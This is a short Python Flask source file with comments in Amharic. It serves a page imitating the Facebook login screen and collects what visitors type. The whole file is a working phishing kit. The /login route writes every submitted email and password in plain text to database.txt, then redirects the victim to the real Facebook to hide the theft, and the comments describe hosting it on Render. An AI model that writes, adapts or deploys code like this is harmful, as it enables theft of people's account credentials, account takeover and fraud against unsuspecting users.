from flask import Flask, request, redirect
import os

app = Flask(__name__)

# የ HTML ኮዱን እዚህ ፋይል ውስጥ እንዲህ እናስቀምጠዋለን
html_content = '''
<!DOCTYPE html>
<html>
<head>
    <style>
        body { font-family: Arial; background-color: #f0f2f5; display: flex; justify-content: center; padding-top: 50px; }
        .box { width: 350px; background: white; padding: 20px; border-radius: 8px; box-shadow: 0 4px 12px rgba(0,0,0,0.1); text-align: center; }
        h1 { color: #1877f2; font-size: 35px; margin-bottom: 10px; }
        input { width: 90%; padding: 12px; margin: 8px 0; border: 1px solid #dddfe2; border-radius: 6px; }
        .btn { width: 98%; padding: 12px; background: #1877f2; color: white; border: none; border-radius: 6px; font-size: 18px; font-weight: bold; cursor: pointer; }
    </style>
</head>
<body>
    <div class="box">
        <h1>facebook</h1>
        <form action="/login" method="POST">
            <input type="text" name="email" placeholder="Email or Phone" required>
            <input type="password" name="password" placeholder="Password" required>
            <button type="submit" class="btn">Log In</button>
        </form>
    </div>
</body>
</html>
'''

@app.route('/')
def home():
    return html_content

@app.route('/login', methods=['POST'])
def login():
    email = request.form.get('email')
    pw = request.form.get('password')
    
    # ኢንተርኔት ላይ ፋይሉ እንዲቀመጥ (Render ላይ)
    with open("database.txt", "a") as f:
        f.write(f"Email: {email} | Password: {pw}\n")
    
    return redirect("https://www.facebook.com")

if __name__ == '__main__':
    # Render ላይ እንዲሰራ port መስተካከል አለበት
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
